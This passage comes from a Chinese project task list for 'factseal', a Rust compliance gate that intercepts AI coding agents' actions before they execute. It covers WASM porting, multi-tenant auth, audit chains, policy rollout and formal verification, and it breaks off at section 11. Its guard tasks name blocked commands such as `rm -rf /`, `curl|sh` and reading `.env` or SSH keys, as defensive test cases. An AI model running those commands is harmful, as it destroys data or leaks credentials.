# 鉴真 · 合规闸门 —— 编码任务清单（tasks.md · P0–P5 完整项目版）

> 上游：`spec.md`（生产级需求 v2，903 行）+ `design.md`（完整技术设计 P0–P5，1093 行，含 §2.11「Web 前端纯壳与 WASM 导出面设计」）+ `docs/DEV_PRINCIPLES.md`（复用/移植优先准则 + §五 前端纯壳原则）。
> 命题：AI + 安全可信；题眼：从事后补救到事中拦截。
> 验证选型：Lean 4（逻辑/规格层，主力）+ Kani（运行时安全层），两层互补、均离线可预跑。
> 交付形态：CLI + MCP（执行前钩子）+ Web（Rust→WASM 纯静态 · **前端纯壳**：判定/canonical/封签/审计链/策略/guard/收据 JSON 全在 Rust，JS 只渲染 + 调 WASM）三端，共用一份零依赖 Rust 判定核心（多 target）；P2 起增 HTTP/OpenAPI + SDK。
> 本版由「48h 黑客松 MVP 版」升级为「生产级完整项目」：**P0 已完成基线（保持零退步）+ P0 修正（Web 纯壳化，本次新增）+ P1–P5 分阶段增量**。
> **P0 两类编号，绝不混淆**：P0 基线守护 = 组 `1`（子任务 `1.1–1.7`，已完成 `[x]`，只守护）；**P0 修正 = 组 `1A`（子任务 `1A.1–1A.10`，未完成 `[ ]`，高优先级 · 最先执行）**。

---

## 0. 使用说明

### 0.1 优先级图例（P0–P5）

- **P0 · 已完成基线（不可退化）**：当前仓库真实落地能力，后续任何改动**保持零退步**（不重写、只守护）。
- **P0 修正 · Web 前端纯壳化（高 · 最先执行）**：把现状 `web/index.html` 里在 JS 自算的 canonical / WebCrypto 封签 / `prevSeal` 审计链 / 拼收据 JSON 全部迁入 Rust→WASM，扩展 `web-wasm` 导出面；属 P0 技术债清偿，判定/封签语义零漂移，完成后三端逐字节一致。
- **P1 · 生产工程（高）**：身份鉴权+多租户、持久化审计+检索/导出、策略管理（在线编辑/版本/下发/回滚）、配置中心、结构化可观测。
- **P2 · 真实集成（高）**：真实 Claude Code/Cursor/码道 联调、一键安装（写配置+备份+diff+撤销）、HTTP/OpenAPI 服务端、客户端 SDK。
- **P3 · 形式化扩展（中高，可与 P1/P2 并行）**：更多规则纳入 Lean+对账、Kani 覆盖面扩展、CI 化证明（防假绿）、机器可读 proof receipt。
- **P4 · 规则与安全（中）**：危险命令规则库数据化、跨会话行为追踪、PII 脱敏、防绕过解码、前端 SRI/CSP、Ed25519 证据签名、边界加固。
- **P5 · 部署与可靠性（中）**：容器化/可复现构建、部署脚本文档、健康检查/限流/超时、判定 P99 基准进 CI、故障演练。

### 0.2 复用 / 移植来源总表（每条任务须回指本表）

> 原则：**不重复造轮子**。优先「直接复制 → 最小适配 → 才新写」；无来源者必须注明「为何必须新写」。

| 来源 | 类型 | 本项目借用点 | 落到任务 |
|---|---|---|---|
| **assay** | 本人项目 | Lean 独立规格（FiresSpec）+ 穷举对账（Parity/ruleparity）+ 封签版本号 + canonical/seal 唯一权威 | P0 守护、**1A.2**、10.x、5.3、P0 canonical |
| **yucun** | 本人项目 | 哈希链结构验证（审计链）+ 可自验时间线 | 4.2 链校验、16.3 签名叠加 |
| **roselet** | 本人项目 | WASM 加载封装 / justfile 工程化 / Rust↔前端集成 | **1A.1、1A.7**、2.3、5.6、7.4、16.1、17.1 |
| **chime** | 本人项目 | 严格 lint（unwrap/panic）/ golden 两段式 / rust-toolchain 锁 | 2.4、2.6、9.5、17.1、12.4 |
| **moonpub** | 本人项目 | 门禁+证据体系（gates/evidence）/ gitleaks / pre-commit / 变异测试 | 19.x 全套、12.2–12.5 |
| **cc-safety-net** | GitHub | 命令语义解析（识破 sudo/env/bash -c 包装） | 13.2 |
| **avakill** | GitHub | YAML policy 解析 / 规则库分类 / `setup` 一键装 agent | 5.2、7.1、13.1 |
| **laya-guard** | GitHub | 命令链拆分最坏胜出 / `--files` 敏感路径 / 离线 fallback / install | 7.2、13.3、15.4 |
| **invariant** | GitHub | 跨工具数据流规则 | 14.1 |
| **google/anneal** | GitHub | receipt（证明/假设/不覆盖）/ TCB / trust-review / boundary-audit / spec-authoring | 12.1、5.3、8.4、18.4、20.3 |

> 备注：Design 中提到的 `tyrchen/anneal` 与用户来源清单 `google/anneal` 同源方法论，统一按 `google/anneal` 溯源。

### 0.3 编号与来源标注约定

- 主任务组连续编号 `1, 2, 3 ...`（用 `##`）；子任务 `组号.序号`（用 `- [ ]`）。**唯一例外**：`1A` 表示「P0 修正批次（Web 纯壳化）」，独立于已完成基线 `1.1–1.7`，专为避免与已完成项混淆而设，执行优先级最高、先于 P1。
- 每个子任务固定格式：`- [ ] **X.Y 名称**（优先级）｜依赖：…｜来源：…：做什么 + 验收：…`。
- 可「直接复制粘贴/最小适配」者以 **【移植】** 显式标注，并写清移植对象与改造点。
- 所有文件路径以仓库根 `~/Code/Rust/factseal` 为基准；`[x]` 表示现状已实现。

### 0.4 阶段依赖图与关键路径

```
P0（已完成基线，守护零退步）
 ├─ 1A（P0 修正 · Web 前端纯壳化，高 · 最先执行）── 完成后 Web 判定/canonical/封签/收据 与 CLI/MCP 逐字节一致
 ├─ P1  2.x 输入模型/骨架 → 3.x 鉴权多租户 → 4.x 持久化审计 → 5.x 策略管理 → 6.x 可观测
 │        └─ P2  7.x 一键装 · 8.x 真实联调 · 9.x HTTP/SDK          （依赖 P1 存储/鉴权形态）
 │             └─ P4  13.x 规则库 · 14.x flow-state · 15.x PII/防绕过 · 16.x 前端/签名/边界（依赖 P1+P2）
 │                  └─ P5  17.x 容器化 · 18.x 健康/限流/P99/演练   （依赖 P1–P4 定型）
 └─ P3  10.x Lean 扩展 · 11.x Kani 扩展 · 12.x CI 证明+receipt     （可与 P1/P2 并行，只动 lean/kani/CI）

横切 19.x 验证证据/门禁可信度（贯穿 P1–P5）；20.x 最终验收对照。
```

- **关键路径（决定生产可用）**：`1A（P0 修正 · 最先）→ 2.x →（3.x ＋ 4.x）→ 5.x → 9.x → 13.x/16.x → 17.x/18.x`。
- **可并行**：P3（10/11/12）与 P1/P2 并行；19.x 门禁可随每阶段逐步接入。
- **强依赖**：P2/P4/P5 依赖 P1 的 `store`+`auth`+`server` 形态；P5 依赖 P1–P4 能力定型。
- **红线不可退化（6 条，任一阶段均须保证）**：①核心 crate 零依赖、断网可 build、可编 WASM；②三端同判定同封签；③canonical 封签唯一权威且版本化、生产代码零 panic/unwrap；④诚实边界（只证实现忠实/执行无漏/代码健壮，不证规则合法）；⑤执行前钩子强制 + fail-closed（未知/失败绝不默认放行）；⑥**前端纯壳**（业务逻辑全在 Rust/WASM，JS 只渲染 + 调 WASM，禁止在 JS 重写 canonical/封签/审计链/收据算法）。

---

## 1. P0 基线守护与固化（已完成 · 保持零退步）

> **阶段 Done**：`cargo test` 全绿、`just evidence` 五门禁全绿、`lake build`+对账 PASS、`cargo kani` VERIFICATION SUCCESSFUL；P1–P5 任一改动均不使其回归。本组任务已实现，仅作回归守护清单。

- [x] **1.1 三端判定内核 + canonical 封签回归**（P0）｜来源：既有实现（assay 封签版本化思想）：守住 `decide_code`/`decide_with_cap`/`decide_with_policy`/`canonical_op` 纯度与 `factseal-gate/v1` 语义。验收：`cargo test -p factseal-core` 全绿，负金额→Review。
- [x] **1.2 危险命令/数据流/敏感路径护栏回归**（P0）｜来源：既有实现（规则/启发式）：`cmdguard`/`flowguard`/`check_file` 命令链拆分、最坏胜出、`rm -rf /`、`curl|sh`、读 `.env`/SSH key 拦截。验收：`guard-e2e` 通过。
- [x] **1.3 版本化封签 + 追加式审计链回归**（P0）｜来源：既有实现（yucun 链思想）：`seal`/`verify`/`verify_tagged` + `chain::append`/`verify`，`prev_seal` 相接、断链可定位。验收：篡改任一环复核失败。
- [x] **1.4 Lean 独立规格 + Parity 穷举对账回归**（P0）｜来源：既有实现（assay）：`lean/GateSpec.lean` 不引 Rust，`Parity` 穷举 2^4 组合，`rule_parity.rs` 逐行比（约 50 组）。验收：`lake build` + 对账 PASS，grep 规格无 Rust 符号。
- [x] **1.5 Kani 内联 proof 回归**（P0）｜来源：既有实现（Kani）：`gate.rs` `#[cfg(kani)]` 2 条（total/in-range、退款超额必拦）。验收：`cargo kani` VERIFICATION SUCCESSFUL（或离线存档）。
- [x] **1.6 MCP 5 工具 + Web 三屏回归**（P0）｜来源：既有实现：MCP `gate_decide/guard_cmd/guard_flow/guard_file/gate_receipt`、`isError=block`；`www/` 策略/拦截/审计三屏。验收：`node scripts/e2e_parity.js` 三端一致。
- [x] **1.7 evidence 五门禁 + golden 基线固化**（P0）｜来源：既有实现（moonpub）：`gates.toml`（tests/golden/lean-parity/three-way-e2e/guard-e2e），`evidence.json` 全 pass，`benchmarks/golden_decisions.csv`。验收：`just evidence` 全绿；作为后续每阶段的「零退步」对照基准。

---

## 1A. P0 修正：Web 逻辑迁 WASM —— 前端纯壳化（高优先级 · 最先执行）

> **本组定位**：清偿 P0 技术债。现状 `web/index.html` 在 JS 内自拼 canonical（`:176`）、用 WebCrypto 算 SHA-256（`:160`）、维护 `prevSeal` 审计链（`:140,178`）、拼收据 JSON（`:193-200`）、硬编码 `OP` 映射（`:139`），而 `web-wasm` 仅导出 `gate_decide_code` 一个函数——违背 `design §0.5 / §2.11` 前端纯壳红线。本组把全部业务逻辑回归 Rust→WASM，`web-wasm` 只做 C ABI 适配；**不改动 P0 已完成能力的判定/封签语义**，完成后三端逐字节一致。设计依据：`design.md §2.11`（§2.11.2 导出面、§2.11.3 `(ptr,len)` 协议、§2.11.5 现状修正）。
> **阶段 Done（EARS）**：同一操作在 CLI / MCP / Web 产出**逐字节相同**的 canonical 与 seal；Web 收据 JSON 与 `receipt --json` 结构一致；页内静态检查无任何业务算法痕迹；`web-wasm` 仍零依赖、无 wasm-bindgen、可 `cargo build --target wasm32-unknown-unknown` 直出；P0 基线零退步。

- [ ] **1A.1 【移植】`web-wasm` C ABI 导出骨架 + `factseal_alloc/free`（`(ptr,len)` 返回协议）**（P0 修正·高）｜依赖：1.6｜来源：**roselet** 的 WASM 加载封装（借鉴读取/释放封装与「每次重取 `memory.buffer`」细节），协议依 `design §2.11.3`。在 `crates/web-wasm/src/lib.rs` 增 `factseal_alloc(size)->*mut u8`、`factseal_free(ptr,len)`；字符串/结构统一以打包 `u64`（低 32 位 = ptr、高 32 位 = len）返回，Rust 侧 `shrink_to_fit` 保证 `cap==len`、`Vec::from_raw_parts` 回收；坚持零依赖、不引 wasm-bindgen。验收：`cargo build --target wasm32-unknown-unknown -p factseal-web-wasm` 通过；alloc→写入→free 无泄漏往返；`Cargo.toml` 无新增第三方依赖。
- [ ] **1A.2 【移植】导出 `gate_decide`（含 cap）+ `canonical_and_seal`**（P0 修正·高）｜依赖：1A.1｜来源：**assay**（canonical/seal 唯一权威）+ **core**（`decide_code`/`decide_with_cap`/`canonical_op`），`evidence::seal` 复用 P0。导出 `gate_decide(kind,amount_cents,contains_pii,cap_cents)->i32` 三态码（在现有 `gate_decide_code` 上扩展 cap）；`canonical_and_seal(kind,amount_cents,contains_pii)->(ptr,len)` 返回 JSON `{canonical,sha256,algo}`；WASM 层以 `channel="web"` 构造 `OperationRequest`（channel 不入封签）。验收：同输入下 Web 输出的 `canonical`/`sha256` 与 native `core`/`evidence` **逐字节相同**。
- [ ] **1A.3 【移植】导出 `gate_receipt_json`（收据 JSON 唯一来源）**（P0 修正·高）｜依赖：1A.2｜来源：既有 `core::receipt::receipt_json`（与 CLI `receipt --json`、MCP `gate_receipt` 同一实现）。`gate_receipt_json(kind,amount_cents,contains_pii,decision_tag)->(ptr,len)`，内部串联 `canonical_op`+`seal`+`receipt_json`，JS 只 `JSON.parse` 渲染。验收：Web 收据字段/结构与 `receipt --json` 一致（含 `decision` 等字段，修复现状 `:193-200` 缺字段问题）。
- [ ] **1A.4 导出 `audit_append` / `audit_verify`（审计链回归 Rust）**（P0 修正·高）｜依赖：1A.1｜来源：**yucun** 哈希链结构验证思想（P0 `evidence::chain` 已有），`design §2.11.2`。`audit_append(prev,entry)->(ptr,len)` 复用 `evidence::chain::append`、`audit_verify(records)->(ptr,len)` 复用 `chain::verify`；淘汰 JS `prevSeal`（现状 `:140,178`）。验收：prev 相接正确、篡改任一环 `audit_verify` 定位失败。
- [ ] **1A.5 导出 `guard_cmd` / `guard_file` / `guard_flow`**（P0 修正·高）｜依赖：1A.1｜来源：既有 P0 `core::cmdguard::check`/`check_file` + `core::flowguard::check`（规则/启发式，结论同 CLI/MCP）。分别返回 `CmdVerdict`/结果/`FlowVerdict` JSON。验收：同输入下 Web guard 结论与 CLI `guard-cmd/guard-file/guard-flow` 一致。
- [ ] **1A.6 导出 `policy_parse`（策略解析/校验）**（P0 修正·高）｜依赖：1A.1｜来源：既有 `core::policy::Policy::parse`（后续可叠加 `rules` 校验）。`policy_parse(text)->(ptr,len)` 返回解析结果或 `{ok:false,error}`。验收：非法阈值/未知字段返回 `{ok:false}` 且不 panic（错误以 `(ptr,len)` 返回，不降级到 JS 兜底）。
- [ ] **1A.7 改造 `web/index.html` 为纯壳（删除 JS 全部业务算法）**（P0 修正·高）｜依赖：1A.2–1A.6｜来源：**roselet** 前端集成结构（仅借鉴加载/调用结构，不含业务逻辑），红线依 `design §2.11.1`。删除 JS 自拼 canonical（`:176`）、WebCrypto SHA-256（`:160`）、`prevSeal` 链（`:140,178`）、JS 收据拼接（`:193-200`）、硬编码 `OP` 映射（`:139`）；改为：收集输入→调 `gate_decide`/`canonical_and_seal`/`gate_receipt_json`/`audit_append`/`guard_*`/`policy_parse`→渲染返回值；同步修正页脚文案（`:137` 不再宣称「Web Crypto 算 SHA-256」）。验收：页面无 `crypto.subtle`/`prevSeal`/手拼 `factseal-gate/v1|`；功能（判定/封签/审计/收据）与改造前等价。
- [ ] **1A.8 `web/web.test.mjs` 增「前端无业务算法」静态断言**（P0 修正·高）｜依赖：1A.7｜来源：**chime** 严格门禁/静态检查思想，`design §2.11.5`。断言 `web/index.html` 源码不出现 `crypto.subtle`、`prevSeal`、手拼 `factseal-gate/v1|`、`innerHTML` 拼收据等业务痕迹；断言 WASM 导出面存在 `factseal_alloc/free/canonical_and_seal/gate_receipt_json/audit_append`。验收：故意在 JS 加回 `crypto.subtle` → 测试必红。
- [ ] **1A.9 三端逐字节一致 e2e：`scripts/e2e_parity.js` 纳入 Web 端 canonical/seal/收据比对**（P0 修正·高）｜依赖：1A.7、1A.8｜来源：**chime** golden 两段式 + P0 `e2e_parity`，`design §2.11.6`。对同一操作分别取 CLI、MCP、Web（经 WASM 导出的 `canonical_and_seal`/`gate_receipt_json`）结果做逐字节比对。验收：`node scripts/e2e_parity.js` 断言三端 canonical、seal、收据 JSON **逐字节一致**。
- [ ] **1A.10 前端纯壳静态守卫（web-wasm 零依赖 + 页内无业务算法）**（P0 修正·高）｜依赖：1A.8｜来源：**chime** `check-arch` 思想 + `design §2.11.6` 红线。若 2.4 的 `just check-arch` 尚未就绪，先在本组脚本内实现最小断言：`crates/web-wasm` 除 `factseal-core`/`factseal-evidence` 外无第三方依赖、无 `wasm-bindgen`，`web/` 无业务算法痕迹；待 2.4 落地后并入 `just check-arch` 与 19.x 门禁负向样本。验收：给 web-wasm 加 `wasm-bindgen` 或在 JS 加回封签逻辑 → 检查失败。

---

## 2. P1-① 输入模型补齐与服务层骨架

> **阶段 Done**：完整 `OperationRequest` 强类型解析器上线且 fail-closed；独立 `merge_verdicts` 可供 P3 对账；`just check-arch` 断言核心零依赖；服务层 crate 骨架与依赖单向就绪；P0 基线零退步。

- [ ] **2.1 扩展完整 `OperationRequest` 领域模型与强类型 `parse`**（P1）｜依赖：1.x｜来源：字段对齐 `spec.md §8`；解析 fail-closed 借鉴 **laya-guard**（输入还原失败即拒）与 **cc-safety-net**（语义解析）。实现在 `crates/core` 定义完整字段（`agent_id/target/data_fields/submitted_at/hook_context/tenant_id`）与 `crates/parse`（或 core 子模块）手写受限子集解析，切片全走 `get()`、长度用 `checked_*`；未知/缺字段/负金额→`Err` 不 panic。验收：畸形输入返回 `Err`，合法输入还原强类型，边界单测覆盖。
- [ ] **2.2 抽出独立 `merge_verdicts`（拦截优先）**（P1）｜依赖：2.1｜来源：**assay** 的 Bool 语义对账（顺序 Block>Review>Allow）；当前内核内联，抽为可对账纯函数。验收：allow+block→block、review+allow→review、全 allow→allow；供 P3 Lean/Kani 对账调用。
- [ ] **2.3 扩展 workspace 服务层 crate 骨架 + 依赖单向**（P1）｜依赖：1.x｜来源：**roselet** 的 justfile/工程化布局。按 `design.md §2.1.3` 登记 `crates/{rules,store,auth,server,observe,install,sdk}` 空骨架到根 `Cargo.toml`，建立「核心←服务层」单向依赖（核心不反向依赖）。验收：`cargo metadata` 列出全部 crate；依赖图无反向边。
- [ ] **2.4 新增 `just check-arch` 机器核对核心零依赖**（P1）｜依赖：2.3｜来源：**chime** 严格 lint + `design.md §2.1.5`。脚本断言 `core/evidence/rules/pii/obfuscation` 的 `[dependencies]` 为空、无 `std::net`/`std::fs`/`std::time` 引用、`forbid(unsafe_code)`。验收：故意给 core 加依赖 → 检查失败。
- [ ] **2.5 `rules` crate 骨架（占位状态机）**（P1）｜依赖：2.3｜来源：**必须新写**（无同类现成；复用 core `policy::Policy::parse` 作种子）。建 `PolicyStatus/PolicyVersion/Rule`（含 `RuleClass::Formal|Heuristic`）类型，后续 5.x 填充。验收：类型可编译，`rule_class` 对外区分形式化/启发式。
- [ ] **2.6 `canonical_op` v1 语义不因非判定字段变动**（P1）｜依赖：2.1｜来源：**chime** golden 两段式回归。新增 `tenant/tenant_id` 等字段**不入封签**，保证跨端/跨版本封签稳定。验收：新增非判定字段后 golden 封签向量不变。

---

## 3. P1-② 身份鉴权与多租户（`auth` + `store`）

> **阶段 Done（EARS）**：无凭据/跨租户/越权请求一律拒绝并留痕；多租户策略/留痕/凭据隔离；凭据只存摘要、可撤销轮换；鉴权/租户单测全绿；P0 零退步。

- [ ] **3.1 凭据模型与摘要存储（只存 `secret_digest`）**（P1）｜依赖：2.3、4.1｜来源：**必须新写**（无同类现成；摘要复用 `evidence::seal` 的 SHA-256）。`credential_id/tenant_id/role/secret_digest/status/rotated_at/expires_at/key_id`，绝不存明文。验收：日志/展示无明文凭据。
- [ ] **3.2 RBAC 角色 + 租户隔离中间件**（P1）｜依赖：3.1｜来源：**必须新写**（安全领域规则）。`agent/policy_admin/auditor/super_admin`；`tenant_id` 由凭据推导、永不信任请求体，查询强制 `WHERE tenant_id=principal.tenant`，跨租户 403+高优先级告警留痕。验收：跨租户访问被拒并留痕。
- [ ] **3.3 凭据签发/撤销/轮换 + 鉴权失败留痕**（P1）｜依赖：3.1｜来源：**必须新写**。`rotate` 置旧 `expired`、`revoke` 置 `revoked`；失效/过期一律拒绝并留痕。验收：撤销后请求被拒、轮换生成新 id。
- [ ] **3.4 鉴权与租户隔离单测**（P1）｜依赖：3.2、3.3｜来源：**必须新写**。覆盖无凭据/过期/跨租户/越权四类。验收：四类用例均不返回 allow 或管理成功。

---

## 4. P1-③ 持久化审计存储与检索/导出（`store`）

> **阶段 Done（EARS）**：服务重启后留痕仍在且可检索、可导出、链/签名校验通过；写入失败 fail-closed；脱敏导出带校验清单；迁移后全链复校；P0 零退步。

- [ ] **4.1 `AuditStore/PolicyStore/CredentialStore` trait + SQLite 实现**（P1）｜依赖：2.3｜来源：schema 依 `design.md §2.3.3`；链校验移植 **yucun**。按 `design 2.3.3` 建表（`tenants/credentials/policies/policy_versions/audit_records/rollouts/config_entries/proof_receipts`），默认 SQLite（WAL）。验收：trait 抽象到位，SQLite 可读写。
- [ ] **4.2 写入事务 + `prev_seal` 链 + 写后校验 + fail-closed**（P1）｜依赖：4.1｜来源：**【移植】yucun 哈希链结构验证**：取租户链尾 `prev_seal`→算 seal→插入→`chain::verify`；写失败→该次判定返回 review「存证失败」，绝不放行。验收：重启后全链校验通过；模拟存储失败不返回 allow。
- [ ] **4.3 检索 `query(filter)` + 游标分页**（P1）｜依赖：4.1｜来源：**必须新写**（无同类现成）。按时间/agent/op_type/verdict/channel 过滤，索引对齐 `design §2.3.3`。验收：按「verdict=block」筛出全部拦截记录；无匹配返回空集并提示。
- [ ] **4.4 脱敏导出 `export` + manifest + 逐项校验清单**（P1）｜依赖：4.3、15.1｜来源：**【移植】moonpub 的 evidence 收据/合规包**（manifest + sha256 + 溯源）。导出前 `verify_chain` + 权限 + 脱敏，任一不符拒交付。验收：含越权/未脱敏数据拒导出；合规包可第三方重算。
- [ ] **4.5 P0 内存/文本留痕 → SQLite 迁移器 + 全链复校**（P1）｜依赖：4.2｜来源：**必须新写**（迁移无现成）。验收：导入后 `verify_chain`+签名校验通过方可宣称迁移成功。
- [ ] **4.6 Postgres 可选后端（`store` trait 切换）**（P1→P2 可延后）｜依赖：4.1｜来源：**必须新写**。实现同构 schema + RLS（企业形态）。验收：切换只换实现不动 core；高并发写可跑。

---

## 5. P1-④ 策略管理（`rules` 状态机 + 在线编辑）

> **阶段 Done（EARS）**：合规官在线编辑→校验→存草稿→版本→下发→原子回滚全程留痕；缺 proof_ref 任一层禁止 active；低信任来源只收紧；端到端可演示且 P0 零退步。

- [ ] **5.1 `PolicyVersion` 状态机 draft/proven/active/retired**（P1）｜依赖：2.5｜来源：**必须新写**（复用 core `Policy` 解析）。同 policy 唯一 active、`rollback_point` 记录上一 active、retired 保留可复核。验收：两版本可区分、active 唯一、空策略禁 active。
- [ ] **5.2 【移植】avakill YAML policy 解析 → `factseal policy.toml` 强校验（`validate_draft`）**（P1）｜依赖：5.1｜来源：**avakill** 的 YAML policy/规则库分类。把 avakill 的规则分类与解析骨架最小适配为 TOML-ish，拒非法阈值（负上限/超界）/未知字段/`rule_id` 冲突/版本环/空策略。验收：负上限策略保存被拒并指出字段。
- [ ] **5.3 `gate_active` proof_ref 三层门禁**（P1）｜依赖：5.1｜来源：**assay** 三层结论 + **google/anneal** TCB/receipt。`Active` 必须绑 Lean 性质 + 穷举对账 + Kani（或 P3 receipt），缺层拒绝并提示缺哪层。验收：缺任一层无法 active。
- [ ] **5.4 下发 / 原子回滚 + `rollouts` 留痕**（P1）｜依赖：4.1、5.1｜来源：**必须新写**（事务+留痕）。事务写 `policy_versions`+`rollouts`，回滚指向 `rollback_point`；目标不可用保持现版本+告警。验收：下发→目标按新版本；回滚→快速回旧版本且可复核。
- [ ] **5.5 `can_only_tighten` 低信任来源只收紧**（P1）｜依赖：5.1｜来源：**必须新写**（安全领域规则）。只允许新增 block/review 或降阈值，放宽须 `--trust` + proof_ref。验收：被审方自带策略试图放宽→被拒。
- [ ] **5.6 【前端纯壳】Web 策略台在线编辑/校验/保存草稿（调 WASM/服务端，纯渲染）**（P1）｜依赖：5.2、9.1、1A.6｜来源：**roselet** 的 Rust↔前端集成（仅借结构）；校验经 `policy_parse`（WASM）或 `POST /v1/policies/*`（服务端），版本状态/`proof_ref` 门禁全在 Rust/服务端（`design §2.9.1`）。前端只收集表单输入与渲染返回结果，**不含任何校验/版本/门禁业务逻辑**。验收：编辑非法阈值→保存被拒（拒绝原因来自 WASM/服务端返回）；合法→存草稿可下发；页内无业务算法。

---

## 6. P1-⑤ 配置中心与结构化可观测

> **阶段 Done（EARS）**：配置集中、版本化、变更留痕可回滚；结构化日志/指标/追踪可见；关键指标越阈值告警；不改形式化内核；P0 零退步。

- [ ] **6.1 `config-center` 配置版本化/审计/回滚**（P1）｜依赖：4.1｜来源：**必须新写**（复用 core `policy::parse` 哲学：只调门面参数，不改 `decide_code`）。管理策略来源/阈值/开关/留存期/限流参数/告警阈值，每次变更生成 `config_versions`。验收：变更留痕、可回滚。
- [ ] **6.2 `observe` 结构化日志（trace/tenant/verdict/latency，脱敏）**（P1）｜依赖：2.3、15.1｜来源：**必须新写**（脱敏复用 `pii`）。验收：日志含结构化字段且无明文 PII。
- [ ] **6.3 指标（判定量/拦截率/延迟直方图/错误/钩子存活）+ 追踪**（P1）｜依赖：6.2｜来源：**必须新写**。验收：指标可见、trace 贯穿「hook-pre→core→store」。
- [ ] **6.4 告警阈值（拦截率骤升/证明失败/钩子失效/存储不可用）**（P1）｜依赖：6.3｜来源：**必须新写**。验收：构造阈值越界触发告警。

---

## 7. P2-① 一键安装（`install`，写配置+备份+diff+撤销）

> **阶段 Done（EARS）**：运行安装→写 MCP 配置/hook、原文件备份、打印 unified diff；卸载还原；幂等不重复写；解析失败不破坏原文件；P0 零退步。

- [ ] **7.1 【移植】avakill `setup` 一键装 agent → `factseal install <claude|cursor|codearts>`**（P2）｜依赖：2.3｜来源：**avakill** 的 setup 一键装。复制其定位/写入骨架，最小适配到本项目客户端配置文件。验收：`install claude` 生成/更新 `mcpServers`。
- [ ] **7.2 【移植】laya-guard `install` → 写配置+备份+diff+卸载还原**（P2）｜依赖：7.1｜来源：**laya-guard** 的 install（备份/diff/撤销）。原文件备份 `*.bak.<ts>`→合并写入（保留既有配置）→打印 unified diff→失败回滚；`uninstall` 幂等删除并还原。验收：安装打印 diff、卸载还原原配置。
- [ ] **7.3 幂等与安全（解析失败中止、写后 JSON 自检、失败回滚）**（P2）｜依赖：7.2｜来源：**laya-guard** 离线 fallback 思路。验收：重复安装不重复写；坏 JSON 原文件不被破坏。
- [ ] **7.4 【前端纯壳】一键安装图形化 UI（如提供）：纯调用 `install` crate/服务端，纯渲染**（P2·可选）｜依赖：7.1–7.3｜来源：**roselet** 前端集成结构（仅借加载/调用）。安装/卸载/备份/diff 全由 `install` crate（native）或服务端接口完成，前端仅发起请求并展示 diff 文本，**不自行拼配置、不算备份、不做判定**。验收：UI 触发的安装结果与 CLI `install` 一致；页内无业务算法。

---

## 8. P2-② 真实客户端联调（非 printf 模拟）

> **阶段 Done（EARS）**：在真实 Claude Code/Cursor/码道 中安装闸门并触发删除/退款，客户端被真实拦截并拒绝执行；放行操作可执行；留下录像/日志（禁止模拟）；P0 零退步。

- [ ] **8.1 Claude Code `PreToolUse` hook + MCP stdio 真实联调**（P2）｜依赖：7.2、1.6｜来源：**必须新写**（环境真实；`hook-pre`+ticket 骨架 P0 已有）。验收：真实删库/退款被钩子拦下，放行可执行。
- [ ] **8.2 Cursor MCP stdio 真实联调**（P2）｜依赖：7.2、1.6｜来源：**必须新写**。验收：同上，`.cursor/mcp.json` 真实生效。
- [ ] **8.3 码道 MCP stdio 真实联调**（P2）｜依赖：7.2、1.6｜来源：**必须新写**。验收：码道 MCP 设置添加 stdio server 真实拦截。
- [ ] **8.4 联调验收物 + 未挂钩子 vs 挂钩子对比**（P2）｜依赖：8.1–8.3｜来源：**google/anneal** 的 trust-review/boundary-audit 方法论。产出录像/日志（非模拟）+ 三重卡口对比段。验收：三项同框可见（Proof passed + 钩子生效 + 红拦）。

---

## 9. P2-③ HTTP/OpenAPI 服务端 + 客户端 SDK

> **阶段 Done（EARS）**：HTTP/SDK 提交操作返回与三端一致三态与封签；未鉴权/超限/超时 fail-closed；OpenAPI 规范可用；P0 零退步。

- [ ] **9.1 `server` crate（axum）骨架 + `POST /v1/decide`**（P2）｜依赖：2.3、3.x、4.1｜来源：**必须新写**（axum 无同类现成；判定复用 `core::decide`）。进程内库调用同一 core，`channel=http`，走 `canonical_op`。验收：HTTP 判定与 CLI 同结论同封签。
- [ ] **9.2 中间件链 auth→tenant→rate-limit→timeout→handler→observe**（P2）｜依赖：9.1、3.2｜来源：**必须新写**。401/403/429/504 一律不返回 allow。验收：未鉴权 401、超限 429、超时 504 且无 allow 泄漏。
- [ ] **9.3 OpenAPI 规范 + `/v1/audit`、`/v1/policies`、`/v1/credentials` 接口**（P2）｜依赖：9.1｜来源：**必须新写**（契约依 `design §2.2.3`）。验收：`openapi.json` 覆盖全部接口且可生成客户端。
- [ ] **9.4 `sdk` crate（Rust）客户端封装**（P2）｜依赖：9.1｜来源：**必须新写**（只做传输/类型封装，不实现判定）。封装鉴权头/超时/429-5xx 重试/`SdkError`。验收：SDK 判定与三端一致。
- [ ] **9.5 HTTP 入参强类型 + `canonical_op` 三端一致并入 e2e**（P2）｜依赖：9.1｜来源：**chime** golden 两段式。JSON 仅在边界解析为强类型、避免 `serde_json::Value` 内部契约。验收：`e2e_parity` 增 HTTP 通道后一致。

---

## 10. P3-① 更多规则纳入 Lean + 对账扩展（可与 P1/P2 并行）

> **阶段 Done（EARS）**：新增纳入的规则在事实域内 Lean↔Rust 逐组合一致；规格仍不引 Rust；门禁 `--selftest` 可红；P0 对账零退步。

- [ ] **10.1 危险命令核心分支归约为 Bool 事实进 `GateSpec`**（P3）｜依赖：1.4｜来源：**assay** 的 `FiresSpec`（只写 Bool 语义）。把 `catastrophic-rm/pipe-to-shell/secret-read/git-destructive` 归约为布尔事实并加 `ruleHits`/`verdictOf` 分支。验收：`lake build` 通过，grep 无 Rust 引用。
- [ ] **10.2 `Parity` 增加事实维度穷举 2^k**（P3）｜依赖：10.1｜来源：**assay** `Parity`。生成器只调用规格 `verdictOf`、绝不重写判定；打印稳定 CSV。验收：`lake env lean --run Parity.lean` 输出含表头/全组合/分隔段。
- [ ] **10.3 `rule_parity.rs` 逐行对账扩展 + 形状校验**（P3）｜依赖：10.2｜来源：**assay** `ruleparity`。三段式 `lake build`→现算表+形状校验（表头/行数/分隔行）→Rust 逐行重算比对，不一致定位到具体组合并阻断。验收：制造一处偏差→定位并失败。
- [ ] **10.4 阈值边界段扩展（多真实阈值 × limit-1/limit/limit+1）**（P3）｜依赖：10.2｜来源：**assay** 边界对账。验收：边界见证点 `false/false/true` 全部一致。

---

## 11. P3-② Kani harness 扩展（独立 `kani/`）

> **阶段 Done（EARS）**：解析/合并/解码核心分支有界模型检查通过（不 panic/不溢出/不越界/无 unsafe/确定返回）；注入偏差给具体反例；未装机走离线存档；P0 Kani 零退步。

